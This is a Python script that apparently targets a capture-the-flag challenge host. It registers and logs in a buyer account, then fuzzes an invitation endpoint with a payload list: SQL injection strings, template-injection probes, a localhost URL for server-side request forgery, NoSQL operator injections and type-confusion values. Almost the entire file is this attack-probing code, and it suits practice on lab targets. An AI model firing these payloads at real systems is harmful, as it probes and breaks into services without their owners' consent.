import requests
import random
import string

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

def rand_str(n=6):
    return ''.join(random.choices(string.ascii_lowercase, k=n))

buyer_user = f"b_{rand_str()}"
buyer_pass = "pass123"

s = requests.Session()
s.post(f"{BASE_URL}/register/buyer", json={"username": buyer_user, "password": buyer_pass})
r = s.post(f"{BASE_URL}/login/buyer", json={"username": buyer_user, "password": buyer_pass})

print(f"Logged in as buyer. Cookie: {s.cookies.get_dict()}")

test_payloads = [
    "1234",
    "admin",
    "flag",
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "{{7*7}}",
    "${7*7}",
    "<%= 7*7 %>",
    "#{7*7}",
    "http://127.0.0.1",
    {"$gt": ""},
    {"$ne": None},
    True,
    1,
    [1, 2, 3]
]

for p in test_payloads:
    r_inv = s.post(f"{BASE_URL}/buyer/invite", json={"invitation": p})
    print(f"Invitation payload: {repr(p)} -> Status: {r_inv.status_code}, Response: {r_inv.text[:200]}")
